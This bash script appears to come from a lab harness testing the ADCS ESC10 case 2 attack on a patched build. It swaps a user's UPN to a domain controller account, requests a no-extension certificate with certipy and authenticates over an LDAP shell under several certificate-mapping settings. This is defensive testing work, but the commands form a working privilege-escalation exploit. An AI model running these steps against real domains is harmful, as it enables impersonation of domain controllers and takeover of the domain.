#!/usr/bin/env bash
# R3b block 4a, row 72 on 707: ESC10 case 2 with a no-extension certificate,
# with verification of the UPN write and of the issued SAN before any bind.
# The first 707 run (11/12/2026) requested while alice's UPN was stale, so the
# certificate carried SAN UPN administrator@lab.local and a CA-written SID
# extension; that run is discarded.
set -uo pipefail
BR="${BR:-patched-0707}"
. "$(dirname "$0")/../r3/lib.sh"
OUT="$BASE/evidence/03-attacks/esc6/block4a/72b3-$BR-verified"; mkdir -p "$OUT"; cd "$LAB"
guard_branch "$BR"
r3_push_ps
push "$DC01_NAME" r3/ps/r3-22-dc-upn.ps1
push "$DC01_NAME" r3/ps/r3-23-dc-template-flag.ps1
: > "$OUT/run.log"
lg() { log "$*" | tee -a "$OUT/run.log"; }

upn() { local a="$1" t="$2" u="${3:-administrator@lab.local}"
  rm -f "$OUT/upn-$t.txt"
  gc "$DC01_NAME" 120000 -Command "& 'C:\lab\r3-22-dc-upn.ps1' -Action '$a' -User alice -Upn '$u' -Tag '$t'" | tail -3 | tee -a "$OUT/run.log"
  pull "$DC01_NAME" "C:\\lab\\export\\r3-upn-$t.txt" "$OUT/upn-$t.txt"
  grep -aq 'upn_after=' "$OUT/upn-$t.txt" 2>/dev/null
}
tplflag() { local a="$1" t="$2"
  gc "$DC01_NAME" 120000 -Command "& 'C:\lab\r3-23-dc-template-flag.ps1' -Template ESC9-NoSecExt -Action '$a' -Tag '$t'" | tail -3 | tee -a "$OUT/run.log"
  pull "$DC01_NAME" "C:\\lab\\export\\r3-tplflag-$t.txt" "$OUT/tplflag-$t.txt"
}
restart_certsrv() { gc "$CA01_NAME" 180000 -Command "Restart-Service CertSvc -Force; Start-Sleep 8; (Get-Service CertSvc).Status" | tail -2 | tee -a "$OUT/run.log"; }
wait_warm() { local d=$(( $(date +%s) + 1200 )) i=0
  while [ "$(date +%s)" -lt "$d" ]; do i=$((i+1))
    kali "rm -f wtest.pfx; timeout 120 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -template User -out wtest > wtest-req.txt 2>&1; echo RC=\$? >> wtest-req.txt"
    kali "grep -q 'Successfully requested certificate' wtest-req.txt" >/dev/null 2>&1 && { lg "CA warm at $i"; return 0; }
    lg "CA cold at $i"; sleep 45; done; return 1; }

lg "0. template flag and current UPN"
tplflag show 707v-flag
if ! grep -aq 'enroll_flag_after=0x80000' "$OUT/tplflag-707v-flag.txt" 2>/dev/null; then
  lg "template flag is not 0x80000 (item 72a restore did not apply), setting it"
  tplflag set-nosecext 707v-fix
fi
upn show 707v-before
lg "restarting CertSvc so the restored 0x80000 flag is loaded (the AD value was verified, the running CA may still hold the cleared flag from item 72a)"
restart_certsrv
wait_warm || lg "warm wait failed"

got=0
for try in 1 2 3; do
  lg "1.$try set alice UPN to DC01\$ (try $try)"
  if upn set "707v-set$try" 'DC01$@lab.local' && grep -aq 'upn_after=DC01\$@lab.local' "$OUT/upn-707v-set$try.txt"; then
    req_tpl esc10c2b ESC9-NoSecExt
    sleep 3
    cert_inspect esc10c2b
    san=$(kali_raw "openssl x509 -in /tmp/r3/$BR/esc10c2b.pem -noout -ext subjectAltName 2>/dev/null | tr -d '\n'")
    carrier=$(kali_raw "cat /tmp/r3/$BR/esc10c2b-carrier.txt 2>/dev/null | tr -d '\n'")
    lg "  SAN: $san"
    lg "  carriers: $carrier"
    upn restore "707v-r$try" | tail -1
    printf '%s' "$san" | grep -q 'DC01\$@lab.local' && printf '%s' "$carrier" | grep -q 'SID_EXT=ABSENT' && { got=1; break; }
    lg "  cert shape wrong, retry"
  else
    lg "  UPN set did not apply, retry"
  fi
done
[ "$got" = 1 ] || { lg "FAILED to obtain the DC01\$ no-extension certificate"; echo "RESULT: ITEM72B3_707_FAILED"; exit 1; }

lg "2. binds at CMM 0x4 / 0x1F / 0x18, SCBE=2"
for cmm in 0x4 0x1F 0x18; do
  set_dc 2 "$cmm" "72b3v-$cmm" | tail -2 | tee -a "$OUT/run.log"
  kali "printf 'whoami\\nexit\\n' | timeout 150 certipy auth -pfx esc10c2b.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 -ldap-shell > ldap-esc10c2b-$cmm.txt 2>&1; echo RC=\$? >> ldap-esc10c2b-$cmm.txt"
  lg "  CMM $cmm: $(kali "grep -aE 'u:LAB|Authenticated|Failed|error|RC=' ldap-esc10c2b-$cmm.txt | head -2 | tr '\n' ' '")"
done
set_dc 2 0x18 72b3v-restore | tail -2 | tee -a "$OUT/run.log"
lg "3. UPN after the run: $(gc "$DC01_NAME" 60000 -Command "Get-ADUser alice -Properties userPrincipalName | Select -Expand userPrincipalName" | tr -d '\r' | grep -a '@' | tail -1)"

pull_kali_dir "/tmp/r3/$BR" "$OUT/kali"
{
  echo "item72b3 707 verified, branch=$BR, date=$(date '+%d/%m/%Y %H:%M:%S')"
  echo "--- flag ---"; grep -aE 'enroll_flag' "$OUT/tplflag-707v-flag.txt" 2>/dev/null
  echo "--- UPN set/restore ---"; grep -aE 'upn_' "$OUT"/upn-707v-*.txt 2>/dev/null
  echo "--- SAN / carriers ---"; openssl x509 -in "$OUT/kali/esc10c2b.pem" -noout -subject -ext subjectAltName 2>/dev/null; cat "$OUT/kali/esc10c2b-carrier.txt" 2>/dev/null
  for c in 0x4 0x1F 0x18; do echo "--- CMM $c ---"; grep -aE 'after_scbe|after_cmm_hex' "$OUT/state-dc-72b3v-$c.txt" 2>/dev/null; grep -aE 'u:LAB|Authenticated|Failed|error|RC=' "$OUT/kali/ldap-esc10c2b-$c.txt" 2>/dev/null | head -4; done
} > "$OUT/summary.txt"
cat "$OUT/summary.txt"
echo "RESULT: ITEM72B3_707_DONE"
